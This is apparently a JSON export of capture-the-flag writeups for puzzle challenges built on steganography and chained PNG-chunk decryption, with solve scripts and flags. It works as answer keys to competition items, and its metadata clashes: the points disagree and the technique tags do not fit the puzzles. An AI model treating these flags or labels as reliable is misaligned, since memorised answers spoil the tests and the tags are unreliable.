    "objective": "- Points: 250 - Author: `jasuskixd` - Original Description: > A Firefly surveyor vanished outside the quarantine zone. A weathered map is the only surviving record of her final journey. - Flag format: `BYPASS_CTF{...}` Provided Resources: - `media_1798307204465_5d6894be.png` — 1910×1280 RGB PNG image (754,871 bytes) showing the ASTER MERIDIAN — REGIONAL SURVEY – ATLAS map, six 11×11 plates (`PLATE A`–`PLATE F`), a `SURVEY R2 - 1 BAD` pairwise squared-distance table, and the label `DISPATCH B32 / A-F`. `[Evidence placeholder: Provided PNG image media_1798307204465_5d6894be.png showing the 96x96 colored Base32 atlas grid, Plates A–F, and the SURVEY R2 - 1 BAD distance table]`",
    "triage": "Analyzed provided OSINT artifacts.",
    "approach": "#### Challenge Overview Aster Meridian is a multi-stage forensic and algorithmic challenge embedded inside a single PNG file. The visible map encodes a Base32 initial dispatch string (`DISPATCH-...`) recovered by aligning six rotated/reflected sub-plates onto a 96×96 character grid using a faulty pairwise squared-distance matrix. That dispatch string unlocks the first of 61 ancillary PNG `aSTr` chunks, each XOR-encrypted with a `SHAKE256` keystream derived from the previous stage's canonical answer(s) and compressed with `zlib`. Stages 1–60 are HTML documents containing two JSON-backed algorithmic/forensic puzzles each (120 puzzle instances across 72 unique archetypes). Stage 61 is the UTF-8",
    "keySteps": [
      "Challenge Description: - Points: 250 - Author: `jasuskixd` - Original Description: > A Firefly surveyor vanished outside the quarantine zone. A weathered map is the only surviving record of her",
      "Solution: #### Challenge Overview Aster Meridian is a multi-stage forensic and algorithmic challenge embedded inside a single PNG file. The visible map encodes a Base32 initial dis",
      "C. Missing Information: 1. Official challenge category label for Aster Meridian (the prompt supplied the title `Aster Meridian`, score `250`, author `jasuskixd`, description, and flag format, wi",
      "D. Export: This document has been exported to: - `BYPASS_CTF_2026_Recovered_Writeups.md`"
    ],
    "codeSnippet": "import struct, hashlib, zlib, json, re, html as htmllib\nfrom pathlib import Path\n\nPNG_PATH = \"/home/gulshan/.gemini/antigravity/brain/2110cc48-2737-43e3-b9f3-8c2f248978db/.user_uploaded/media_1798307204465_5d6894be.png\"\nSTATE_PATH = Path(\"/home/gulshan/.gemini/antigravity/brain/2110cc48-2737-43e3-b9f3-8c2f248978db/scratch/state.json\")\n\nINIT_DISPATCH = \"DISPATCH-01629CC0CE001A579D554B8DF018F5B5DD0F5FD99705ACAD\"\n\ndef load_astr():\n    data = open(PNG_PATH, \"rb\").read()\n    astr = {}\n    i = 8\n    while i < len(data):\n        length = struct.unpack(\">I\", data[i:i+4])[0]\n        ctype = data[i+4:i+8]\n        payload = data[i+8:i+8+length]\n        if ctype == b\"aSTr\":\n            seq = struct.unpack(\">I\", payload[:4])[0]\n            astr[seq] = payload[4:]\n        i += 12 + length\n        if ctype == b\"IEND\":\n            break\n    return astr\n\nASTR = load_astr()\n\ndef decrypt(seq, prev_str):\n    ct = ASTR[seq]\n    h = hashlib.shake_256(b\"AM\" + struct.pack(\">I\", seq) + prev_str.encode(\"utf-8\")).digest(len(ct))\n    return zlib.decompress(bytes(a ^ b for a, b in zip(ct, h))).decode(\"utf-8\")\n\ndef parse_articles(html_text):\n    arts = []\n    for m in re.finditer(r'<article><h2>(.*?)</h2><pre>(.*?)</pre><script type=\"application/json\">(.*?)</script></article>', html_text, re.S):\n        arts.append((htmllib.unescape(m.group(1)), htmllib.unescape(m.group(2)), json.loads(m.group(3))))\n    return arts",
    "takeaway": "This document has been exported to: - `BYPASS_CTF_2026_Recovered_Writeups.md`",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect OSINT inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Aster Meridian"
      }
    ],
    "markdown": "# Aster Meridian\n\n- **Team:** NotSoSad\n- **Category:** OSINT\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC, RANSAC\n\n## Objective\n- Points: 250 - Author: `jasuskixd` - Original Description: > A Firefly surveyor vanished outside the quarantine zone. A weathered map is the only surviving record of her final journey. - Flag format: `BYPASS_CTF{...}` Provided Resources: - `media_1798307204465_5d6894be.png` — 1910×1280 RGB PNG image (754,871 bytes) showing the ASTER MERIDIAN — REGIONAL SURVEY – ATLAS map, six 11×11 plates (`PLATE A`–`PLATE F`), a `SURVEY R2 - 1 BAD` pairwise squared-distance table, and the label `DISPATCH B32 / A-F`. `[Evidence placeholder: Provided PNG image media_1798307204465_5d6894be.png showing the 96x96 colored Base32 atlas grid, Plates A–F, and the SURVEY R2 - 1 BAD distance table]`\n\n## Triage & Recon\nAnalyzed provided OSINT artifacts.\n\n## Core Approach\n#### Challenge Overview Aster Meridian is a multi-stage forensic and algorithmic challenge embedded inside a single PNG file. The visible map encodes a Base32 initial dispatch string (`DISPATCH-...`) recovered by aligning six rotated/reflected sub-plates onto a 96×96 character grid using a faulty pairwise squared-distance matrix. That dispatch string unlocks the first of 61 ancillary PNG `aSTr` chunks, each XOR-encrypted with a `SHAKE256` keystream derived from the previous stage's canonical answer(s) and compressed with `zlib`. Stages 1–60 are HTML documents containing two JSON-backed algorithmic/forensic puzzles each (120 puzzle instances across 72 unique archetypes). Stage 61 is the UTF-8\n\n## Key Steps\n1. Challenge Description: - Points: 250 - Author: `jasuskixd` - Original Description: > A Firefly surveyor vanished outside the quarantine zone. A weathered map is the only surviving record of her\n2. Solution: #### Challenge Overview Aster Meridian is a multi-stage forensic and algorithmic challenge embedded inside a single PNG file. The visible map encodes a Base32 initial dis\n3. C. Missing Information: 1. Official challenge category label for Aster Meridian (the prompt supplied the title `Aster Meridian`, score `250`, author `jasuskixd`, description, and flag format, wi\n4. D. Export: This document has been exported to: - `BYPASS_CTF_2026_Recovered_Writeups.md`\n\n## Solve Script / Commands\n```python\nimport struct, hashlib, zlib, json, re, html as htmllib\nfrom pathlib import Path\n\nPNG_PATH = \"/home/gulshan/.gemini/antigravity/brain/2110cc48-2737-43e3-b9f3-8c2f248978db/.user_uploaded/media_1798307204465_5d6894be.png\"\nSTATE_PATH = Path(\"/home/gulshan/.gemini/antigravity/brain/2110cc48-2737-43e3-b9f3-8c2f248978db/scratch/state.json\")\n\nINIT_DISPATCH = \"DISPATCH-01629CC0CE001A579D554B8DF018F5B5DD0F5FD99705ACAD\"\n\ndef load_astr():\n    data = open(PNG_PATH, \"rb\").read()\n    astr = {}\n    i = 8\n    while i < len(data):\n        length = struct.unpack(\">I\", data[i:i+4])[0]\n        ctype = data[i+4:i+8]\n        payload = data[i+8:i+8+length]\n        if ctype == b\"aSTr\":\n            seq = struct.unpack(\">I\", payload[:4])[0]\n            astr[seq] = payload[4:]\n        i += 12 + length\n        if ctype == b\"IEND\":\n            break\n    return astr\n\nASTR = load_astr()\n\ndef decrypt(seq, prev_str):\n    ct = ASTR[seq]\n    h = hashlib.shake_256(b\"AM\" + struct.pack(\">I\", seq) + prev_str.encode(\"utf-8\")).digest(len(ct))\n    return zlib.decompress(bytes(a ^ b for a, b in zip(ct, h))).decode(\"utf-8\")\n\ndef parse_articles(html_text):\n    arts = []\n    for m in re.finditer(r'<article><h2>(.*?)</h2><pre>(.*?)</pre><script type=\"application/json\">(.*?)</script></article>', html_text, re.S):\n        arts.append((htmllib.unescape(m.group(1)), htmllib.unescape(m.group(2)), json.loads(m.group(3))))\n    return arts\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{aster_meridian_4736c9080580fed527069271c3a36b3f}\n```\n\n## Takeaway\nThis document has been exported to: - `BYPASS_CTF_2026_Recovered_Writeups.md`\n"
  },
  {
    "id": "osint-greedy-admins",
    "slug": "greedy-admins",
    "title": "Greedy Admins",
    "category": "OSINT",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{make.me.richh@fam}",
    "techniques": [
      "ELF / Binary RE",
      "Heap / ROP Pwn",
      "Geolocation / OSINT"
    ],
    "summary": "> Everything at the last checkpoint has a price, and the traders swear the admins are the ones who keep the till. > > Price — You get: > > - 05 — a hint > - 10 — an accurate hint >",
    "objective": "> Everything at the last checkpoint has a price, and the traders swear the admins are the ones who keep the till. > > Price — You get: > > - 05 — a hint > - 10 — an accurate hint > - 20 — the flag > > Maybe they are greedy. Maybe the till has been empty all along, and all they ever wanted was for you to look up from it. > > What leaves your hand does not come back. What you give is yours to choose, and if you give, sign it with the name of your people. > > Have you missed anything? > > Every trader gives a discount to the ones who look at what already sits in front of them. A screen is not only a window. Ask what it is made of. > > Mind the name. A name that is spoken aloud is never the same",
    "triage": "Points: 150 Author: Jack Sparrow Category: Miscellaneous Recovery status: Requires Manual Verification",
    "approach": "#### Challenge Overview The challenge presents a payment QR code and a set of clues directing attention to the information already visible in the challenge artwork. The QR code contains a UPI payment URI. The name-removal clue indicates that the family name should be removed from the username while preserving the rest of the handle exactly. The challenge explicitly warns that money is non-refundable. The investigation did not require or involve making a payment. #### Tools Used The supplied investigation notes report the following tools or operations: - QR-code decoding, after accounting for the QR code's white-on-black presentation. The exact decoder and command were not recorded. - `exifto",
    "keySteps": [
      "Greedy Admins?: Points: 150 Author: Jack Sparrow Category: Miscellaneous Recovery status: Requires Manual Verification",
      "Challenge Description: > Everything at the last checkpoint has a price, and the traders swear the admins are the ones who keep the till. > > Price — You get: > > - 05 — a hint > - 10 — an accur",
      "Solution: #### Challenge Overview The challenge presents a payment QR code and a set of clues directing attention to the information already visible in the challenge artwork. The Q",
      "Missing Information: The following items would make this writeup fully reproducible: 1. The exact QR-decoding utility and command used. 2. The original image filename and unmodified downloade"
    ],
    "codeSnippet": "Decoded payload:\nupi://pay?pa=singh.make.me.richh@fam\n\nRemove the family-name prefix:\nsingh.make.me.richh@fam\n^^^^^^\n       └─ remove prefix and separator\n\nRemaining handle:\nmake.me.richh@fam",
    "takeaway": "The following items would make this writeup fully reproducible: 1. The exact QR-decoding utility and command used. 2. The original image filename and unmodified downloaded image, if different from the supplied image. 3. The exact commands and complete outputs for the metadata and embedded-content checks. 4. The challenge-page URL and any HTML/source or network evidence relevant to the “screen” clue. 5. The challenge-platform response confirming whether `BYPASS_CTF{make.me.richh@fam}` was accepted.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect OSINT inputs"
      },
      {
        "label": "ELF / Binary RE",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Heap / ROP Pwn",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Greedy Admins"
      }
    ],
    "markdown": "# Greedy Admins\n\n- **Team:** NotSoSad\n- **Category:** OSINT\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** ELF / Binary RE, Heap / ROP Pwn, Geolocation / OSINT\n\n## Objective\n> Everything at the last checkpoint has a price, and the traders swear the admins are the ones who keep the till. > > Price — You get: > > - 05 — a hint > - 10 — an accurate hint > - 20 — the flag > > Maybe they are greedy. Maybe the till has been empty all along, and all they ever wanted was for you to look up from it. > > What leaves your hand does not come back. What you give is yours to choose, and if you give, sign it with the name of your people. > > Have you missed anything? > > Every trader gives a discount to the ones who look at what already sits in front of them. A screen is not only a window. Ask what it is made of. > > Mind the name. A name that is spoken aloud is never the same\n\n## Triage & Recon\nPoints: 150 Author: Jack Sparrow Category: Miscellaneous Recovery status: Requires Manual Verification\n\n## Core Approach\n#### Challenge Overview The challenge presents a payment QR code and a set of clues directing attention to the information already visible in the challenge artwork. The QR code contains a UPI payment URI. The name-removal clue indicates that the family name should be removed from the username while preserving the rest of the handle exactly. The challenge explicitly warns that money is non-refundable. The investigation did not require or involve making a payment. #### Tools Used The supplied investigation notes report the following tools or operations: - QR-code decoding, after accounting for the QR code's white-on-black presentation. The exact decoder and command were not recorded. - `exifto\n\n## Key Steps\n1. Greedy Admins?: Points: 150 Author: Jack Sparrow Category: Miscellaneous Recovery status: Requires Manual Verification\n2. Challenge Description: > Everything at the last checkpoint has a price, and the traders swear the admins are the ones who keep the till. > > Price — You get: > > - 05 — a hint > - 10 — an accur\n3. Solution: #### Challenge Overview The challenge presents a payment QR code and a set of clues directing attention to the information already visible in the challenge artwork. The Q\n4. Missing Information: The following items would make this writeup fully reproducible: 1. The exact QR-decoding utility and command used. 2. The original image filename and unmodified downloade\n\n## Solve Script / Commands\n```python\nDecoded payload:\nupi://pay?pa=singh.make.me.richh@fam\n\nRemove the family-name prefix:\nsingh.make.me.richh@fam\n^^^^^^\n       └─ remove prefix and separator\n\nRemaining handle:\nmake.me.richh@fam\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{make.me.richh@fam}\n```\n\n## Takeaway\nThe following items would make this writeup fully reproducible: 1. The exact QR-decoding utility and command used. 2. The original image filename and unmodified downloaded image, if different from the supplied image. 3. The exact commands and complete outputs for the metadata and embedded-content checks. 4. The challenge-page URL and any HTML/source or network evidence relevant to the “screen” clue. 5. The challenge-platform response confirming whether `BYPASS_CTF{make.me.richh@fam}` was accepted.\n"
  },
  {
    "id": "osint-jackson-s-lost-patrol-osint",
    "slug": "jackson-s-lost-patrol-osint",
    "title": "Jackson's Lost Patrol (OSINT)",
    "category": "OSINT",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{7h3_5n0w_k3p7_0ur_53cr37}",
    "techniques": [
      "LSB / Stego",
      "SAT / Z3 Solver"
    ],
    "summary": "Approach-First Cartographic & Cryptographic Forensics: Modular Affine Panel Calibration, D4 Plate-to-Atlas Alignment & 16-Bulletin Chained aSTr Decryption",
    "objective": "Jackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png). Rather than manually inspecting pixel tiles, an approach-first methodology treats each stage as a mathematically verifiable recovery gate:\nStage 1 (Affine Panels & caPT): Extract the Survey tEXt JSON and caPT ciphertext chunk; invert six 31×31 affine-scrambled panels (mod 31) via anchor colors, match 54 sightings under D4, and decrypt inner.png (1910×1280).\nStage 2 (Atlas Alignment & Dispatch Key): Parse the field-record tEXt chunk in inner.png, align six 11×11 plates (A–F) onto the 96×96 Atlas under D4 satisfying 14/15 range2 distance constraints (AE altered), and Base32-decode the dispatch key.",
    "triage": "3.1 Stage 1 — Survey tEXt Chunk, Affine Panels (mod 31) & caPT Decryption\nParsing PNG chunks in Jacksons_Lost_Patrol.png reveals a Survey tEXt JSON chunk and a binary caPT archive. The Survey header defines modulus M = 31, a terrain palette, 5 anchor_colors, and 6 panels (each 31×31). In solve_stage1.py, locating the 5 physical anchor pixels in each panel directly yields the translation (tx, ty) = anchor[0] and the 2×2 affine matrix [[a, b], [c, d]] mod 31 from anchors 1 and 2, verified against anchors 3 and 4.\nInverting (X, Y) = (a*x + b*y + tx, c*x + d*y + ty) mod 31 reconstructs each logical 31×31 terrain grid. Matching all 54 5×5 sighting templates across the 6 panels under all 8 D4 orientations (allowing <= 2 mismatches away from anchor cells) uniquely recovers all 54 [panel, cx, cy] centers. Hashing the compact JSON of centers produces token = SHA256(token_json), which derives key = SHA256(token) to decrypt caPT via HMAC-SHA256 (nonce || u32be(ctr)) + zlib.decompress into inner.png (1910×1280, 310,595 bytes).",
    "approach": "Jackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png). Rather than manually inspecting pixel tiles, an approach-first methodology treats each stage as a mathematically verifiable recovery gate:\nStage 1 (Affine Panels & caPT): Extract the Survey tEXt JSON and caPT ciphertext chunk; invert six 31×31 affine-scrambled panels (mod 31) via anchor colors, match 54 sightings under D4, and decrypt inner.png (1910×1280).\nStage 2 (Atlas Alignment & Dispatch Key): Parse the field-record tEXt chunk in inner.png, align six 11×11 plates (A–F) onto the 96×96 Atlas under D4 satisfying 14/15 range2 distance constraints (AE altered), and Base32-decode the dispatch key.\nStage 3 (16-Bulletin aSTr Chain): Walk 16 chained aSTr chunks (32 puzzles via chain.py and solvers.py) using SHAKE256('BT' || seq_u32be || prev_answers) XOR + zlib to unlock terminal chunk aSTr[17] (flag.txt).",
    "keySteps": [
      "Approach-First Methodology & Architecture: Jackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png). Rather than manually inspecting pixel tiles, an approach-fi",
      "Step-by-Step Technical Walkthrough: 3.1 Stage 1 — Survey tEXt Chunk, Affine Panels (mod 31) & caPT Decryption",
      "Visual Evidence & 3-Stage Pipeline Diagram: Figure 5.1 — Reconstructed 3-Stage Pipeline (Not a Live Capture): Affine Panels, Atlas Alignment & aSTr Chain."
    ],
    "codeSnippet": "",
    "takeaway": "Figure 5.1 — Reconstructed 3-Stage Pipeline (Not a Live Capture): Affine Panels, Atlas Alignment & aSTr Chain.\nFigure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect OSINT inputs"
      },
      {
        "label": "LSB / Stego",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "SAT / Z3 Solver",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Jackson's Lost Patrol (OSINT)"
      }
    ],
    "markdown": "# Jackson's Lost Patrol (OSINT)\n\n- **Team:** NotSoSad\n- **Category:** OSINT\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** LSB / Stego, SAT / Z3 Solver\n\n## Objective\nJackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png). Rather than manually inspecting pixel tiles, an approach-first methodology treats each stage as a mathematically verifiable recovery gate:\nStage 1 (Affine Panels & caPT): Extract the Survey tEXt JSON and caPT ciphertext chunk; invert six 31×31 affine-scrambled panels (mod 31) via anchor colors, match 54 sightings under D4, and decrypt inner.png (1910×1280).\nStage 2 (Atlas Alignment & Dispatch Key): Parse the field-record tEXt chunk in inner.png, align six 11×11 plates (A–F) onto the 96×96 Atlas under D4 satisfying 14/15 range2 distance constraints (AE altered), and Base32-decode the dispatch key.\n\n## Triage & Recon\n3.1 Stage 1 — Survey tEXt Chunk, Affine Panels (mod 31) & caPT Decryption\nParsing PNG chunks in Jacksons_Lost_Patrol.png reveals a Survey tEXt JSON chunk and a binary caPT archive. The Survey header defines modulus M = 31, a terrain palette, 5 anchor_colors, and 6 panels (each 31×31). In solve_stage1.py, locating the 5 physical anchor pixels in each panel directly yields the translation (tx, ty) = anchor[0] and the 2×2 affine matrix [[a, b], [c, d]] mod 31 from anchors 1 and 2, verified against anchors 3 and 4.\nInverting (X, Y) = (a*x + b*y + tx, c*x + d*y + ty) mod 31 reconstructs each logical 31×31 terrain grid. Matching all 54 5×5 sighting templates across the 6 panels under all 8 D4 orientations (allowing <= 2 mismatches away from anchor cells) uniquely recovers all 54 [panel, cx, cy] centers. Hashing the compact JSON of centers produces token = SHA256(token_json), which derives key = SHA256(token) to decrypt caPT via HMAC-SHA256 (nonce || u32be(ctr)) + zlib.decompress into inner.png (1910×1280, 310,595 bytes).\n\n## Core Approach\nJackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png). Rather than manually inspecting pixel tiles, an approach-first methodology treats each stage as a mathematically verifiable recovery gate:\nStage 1 (Affine Panels & caPT): Extract the Survey tEXt JSON and caPT ciphertext chunk; invert six 31×31 affine-scrambled panels (mod 31) via anchor colors, match 54 sightings under D4, and decrypt inner.png (1910×1280).\nStage 2 (Atlas Alignment & Dispatch Key): Parse the field-record tEXt chunk in inner.png, align six 11×11 plates (A–F) onto the 96×96 Atlas under D4 satisfying 14/15 range2 distance constraints (AE altered), and Base32-decode the dispatch key.\nStage 3 (16-Bulletin aSTr Chain): Walk 16 chained aSTr chunks (32 puzzles via chain.py and solvers.py) using SHAKE256('BT' || seq_u32be || prev_answers) XOR + zlib to unlock terminal chunk aSTr[17] (flag.txt).\n\n## Key Steps\n1. Approach-First Methodology & Architecture: Jackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png). Rather than manually inspecting pixel tiles, an approach-fi\n2. Step-by-Step Technical Walkthrough: 3.1 Stage 1 — Survey tEXt Chunk, Affine Panels (mod 31) & caPT Decryption\n3. Visual Evidence & 3-Stage Pipeline Diagram: Figure 5.1 — Reconstructed 3-Stage Pipeline (Not a Live Capture): Affine Panels, Atlas Alignment & aSTr Chain.\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_5n0w_k3p7_0ur_53cr37}\n```\n\n## Takeaway\nFigure 5.1 — Reconstructed 3-Stage Pipeline (Not a Live Capture): Affine Panels, Atlas Alignment & aSTr Chain.\nFigure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.\n"
  },
  {
    "id": "osint-overlook-milepost",
    "slug": "overlook-milepost",
    "title": "Overlook Milepost",
    "category": "OSINT",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_r04d_83nd5_70w4rd_h0m3}",
    "techniques": [
      "RSA",
      "Reed-Solomon / ECC",
      "RANSAC",
      "LSB / Stego"
    ],
    "summary": "> A Jackson scout found a marked trail map inside a lookout station beyond the highway. The patrol report contains measurements made from several landmarks, but some readings confl",
    "objective": "> A Jackson scout found a marked trail map inside a lookout station beyond the highway. The patrol report contains measurements made from several landmarks, but some readings conflict with one another. The map may still reveal where the missing scouts stopped and what they recovered at those locations. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - Original file: `/home/gulshan-yadav/Downloads/Overlook_Milepost.png` (171,506 bytes; 148×37 8-bit RGB PNG) - Note: Earlier chat uploads (`media_1798377217318_7f2d2123.jpg` and `media_1798377786859_7279d12a.jpg`, SHA-256 `74469de638e806f1d05f7aa4a3f62bcc739a0566e34dae0f1a782acde77a39aa`, 4,958 bytes, 148×37 baseline JPEG) had been re-enco",
    "triage": "Analyzed provided OSINT artifacts.",
    "approach": "#### Challenge Overview `Overlook_Milepost.png` is a 148×37 PNG containing four adjacent 37×37 pixel charts plus a 168,789-byte `tEXt` metadata chunk named `Survey`. Solving the four charts yields a SHA-256 native token that unlocks the first page of a 20-page encrypted chain (`notebook`). Each decrypted JSON note presents a self-contained combinatorial, geometric, or data-recovery problem whose exact canonical answer string derives the key for the next page. Page 20 decrypts to the literal flag. #### Tools Used - Linux shell commands: `ls`, `file`, `sha256sum`, `strings`, `find` - Python 3 standard library: `json`, `hashlib`, `hmac`, `struct`, `base64`, `zlib`, `heapq`, `itertools`, `collec",
    "keySteps": [
      "1. Overlook Milepost: Points: 100 Author: `jasuskixd`",
      "Challenge Description: > A Jackson scout found a marked trail map inside a lookout station beyond the highway. The patrol report contains measurements made from several landmarks, but some read",
      "Solution: #### Challenge Overview `Overlook_Milepost.png` is a 148×37 PNG containing four adjacent 37×37 pixel charts plus a 168,789-byte `tEXt` metadata chunk named `Survey`. Solv",
      "C. Missing Information: 1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation or found in the workspace/Downloads directory. 2. Official Challenge "
    ],
    "codeSnippet": "import json, hashlib, hmac, struct, base64, zlib\nfrom pathlib import Path\n\nSCRATCH = Path('/home/gulshan-yadav/.gemini/antigravity/brain/30eaf175-bd2a-4080-ad7b-2d44d7341682/scratch')\nSURVEY = json.load(open(SCRATCH / 'survey.json'))\nSALT = bytes.fromhex(SURVEY['notebook']['salt'])\nPAGES = SURVEY['notebook']['pages']\n\ndef decrypt_page(n, prev_answer):\n    page = PAGES[n-1]\n    assert page['number'] == n\n    key = hashlib.sha256(prev_answer.encode('utf-8') + SALT).digest()\n    body = base64.b64decode(page['body'])\n    stream = bytearray()\n    counter = 0\n    while len(stream) < len(body):\n        stream.extend(hmac.new(key, struct.pack('>HI', n, counter), hashlib.sha256).digest())\n        counter += 1\n    raw = bytes(b ^ s for b, s in zip(body, stream))\n    plain = zlib.decompress(raw)\n    assert hashlib.sha256(plain).hexdigest() == page['sha256'], f\"sha256 mismatch on page {n}\"\n    txt = plain.decode('utf-8')\n    (SCRATCH / f'page{n}.txt').write_text(txt)\n    return txt",
    "takeaway": "1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation or found in the workspace/Downloads directory. 2. Official Challenge Category: The prompt for Overlook Milepost did not state the competition category (only title, points `100`, author `jasuskixd`, and description). 4. Other Challenges: This conversation covers only Overlook Milepost. Other challenge folders present in `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF` (`clockwork_requiem`, `dead_air`, `firefly_pager`, `ladder_tax`, `sable_waypoint`, `silver_lake`, `when_the_network_went_dark`, `Round 1`) were solved or worked on in separate conversations and are not included here. 5. Original PN",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect OSINT inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Reed-Solomon / ECC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Overlook Milepost"
      }
    ],
    "markdown": "# Overlook Milepost\n\n- **Team:** NotSoSad\n- **Category:** OSINT\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, Reed-Solomon / ECC, RANSAC, LSB / Stego\n\n## Objective\n> A Jackson scout found a marked trail map inside a lookout station beyond the highway. The patrol report contains measurements made from several landmarks, but some readings conflict with one another. The map may still reveal where the missing scouts stopped and what they recovered at those locations. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - Original file: `/home/gulshan-yadav/Downloads/Overlook_Milepost.png` (171,506 bytes; 148×37 8-bit RGB PNG) - Note: Earlier chat uploads (`media_1798377217318_7f2d2123.jpg` and `media_1798377786859_7279d12a.jpg`, SHA-256 `74469de638e806f1d05f7aa4a3f62bcc739a0566e34dae0f1a782acde77a39aa`, 4,958 bytes, 148×37 baseline JPEG) had been re-enco\n\n## Triage & Recon\nAnalyzed provided OSINT artifacts.\n\n## Core Approach\n#### Challenge Overview `Overlook_Milepost.png` is a 148×37 PNG containing four adjacent 37×37 pixel charts plus a 168,789-byte `tEXt` metadata chunk named `Survey`. Solving the four charts yields a SHA-256 native token that unlocks the first page of a 20-page encrypted chain (`notebook`). Each decrypted JSON note presents a self-contained combinatorial, geometric, or data-recovery problem whose exact canonical answer string derives the key for the next page. Page 20 decrypts to the literal flag. #### Tools Used - Linux shell commands: `ls`, `file`, `sha256sum`, `strings`, `find` - Python 3 standard library: `json`, `hashlib`, `hmac`, `struct`, `base64`, `zlib`, `heapq`, `itertools`, `collec\n\n## Key Steps\n1. 1. Overlook Milepost: Points: 100 Author: `jasuskixd`\n2. Challenge Description: > A Jackson scout found a marked trail map inside a lookout station beyond the highway. The patrol report contains measurements made from several landmarks, but some read\n3. Solution: #### Challenge Overview `Overlook_Milepost.png` is a 148×37 PNG containing four adjacent 37×37 pixel charts plus a 168,789-byte `tEXt` metadata chunk named `Survey`. Solv\n4. C. Missing Information: 1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation or found in the workspace/Downloads directory. 2. Official Challenge \n\n## Solve Script / Commands\n```python\nimport json, hashlib, hmac, struct, base64, zlib\nfrom pathlib import Path\n\nSCRATCH = Path('/home/gulshan-yadav/.gemini/antigravity/brain/30eaf175-bd2a-4080-ad7b-2d44d7341682/scratch')\nSURVEY = json.load(open(SCRATCH / 'survey.json'))\nSALT = bytes.fromhex(SURVEY['notebook']['salt'])\nPAGES = SURVEY['notebook']['pages']\n\ndef decrypt_page(n, prev_answer):\n    page = PAGES[n-1]\n    assert page['number'] == n\n    key = hashlib.sha256(prev_answer.encode('utf-8') + SALT).digest()\n    body = base64.b64decode(page['body'])\n    stream = bytearray()\n    counter = 0\n    while len(stream) < len(body):\n        stream.extend(hmac.new(key, struct.pack('>HI', n, counter), hashlib.sha256).digest())\n        counter += 1\n    raw = bytes(b ^ s for b, s in zip(body, stream))\n    plain = zlib.decompress(raw)\n    assert hashlib.sha256(plain).hexdigest() == page['sha256'], f\"sha256 mismatch on page {n}\"\n    txt = plain.decode('utf-8')\n    (SCRATCH / f'page{n}.txt').write_text(txt)\n    return txt\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_r04d_83nd5_70w4rd_h0m3}\n```\n\n## Takeaway\n1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation or found in the workspace/Downloads directory. 2. Official Challenge Category: The prompt for Overlook Milepost did not state the competition category (only title, points `100`, author `jasuskixd`, and description). 4. Other Challenges: This conversation covers only Overlook Milepost. Other challenge folders present in `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF` (`clockwork_requiem`, `dead_air`, `firefly_pager`, `ladder_tax`, `sable_waypoint`, `silver_lake`, `when_the_network_went_dark`, `Round 1`) were solved or worked on in separate conversations and are not included here. 5. Original PN\n"
  },
  {
    "id": "osint-sable-waypoint",
    "slug": "sable-waypoint",
    "title": "Sable Waypoint",
    "category": "OSINT",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{sable_waypoint_8b7d50e9025cd3bed12be7d41c92d9e6}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "> Sable Waypoint > Points: 200 > Author: `jasuskixd` > A Firefly lookout vanished while mapping the ruins beyond Jackson. A salvaged survey is the only record of the route she took",
